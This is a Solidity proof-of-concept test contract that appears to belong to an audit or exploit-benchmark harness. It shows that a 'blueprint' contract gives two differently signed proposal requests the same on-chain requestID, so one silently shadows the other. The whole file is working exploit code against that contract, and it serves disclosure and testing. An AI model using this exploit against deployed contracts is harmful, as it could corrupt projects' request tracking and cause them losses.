// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        // Victim signs two distinct proposal requests: different projectIds and different serverURLs,
        // but identical base64RecParam. requestID hash omits projectId AND serverURL.
        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        string memory base64RecParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory serverURL1 = "https://server1.example";
        string memory serverURL2 = "https://server2.example";

        bytes32 digest1 = blueprint.getRequestProposalDigest(pid1, base64RecParam, serverURL1);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, digest1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        bytes32 digest2 = blueprint.getRequestProposalDigest(pid2, base64RecParam, serverURL2);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, digest2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        // Relayer submits both signed requests in the same block
        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid1, base64RecParam, serverURL1, sig1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pid2, base64RecParam, serverURL2, sig2);
        vm.stopPrank();

        // Two distinct signed payloads collapse into the same onchain requestID
        assertEq(req1, req2, "request IDs should be unique per signed payload");

        // Both projects now share the exact same requestProposalID: the second request
        // silently shadows the first and the backend cannot distinguish them.
        (, bytes32 prop1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 prop2,) = blueprint.getProjectInfo(pid2);
        assertEq(prop1, req1, "project1 requestProposalID mismatch");
        assertEq(prop2, req1, "project2 requestProposalID mismatch");
        assertEq(prop1, prop2, "two distinct requests share one requestID");

        // Only one request is trackable via latestProposalRequestID; the other is lost
        assertEq(blueprint.getLatestProposalRequestID(signer), req1, "latest request overwritten");
    }
}
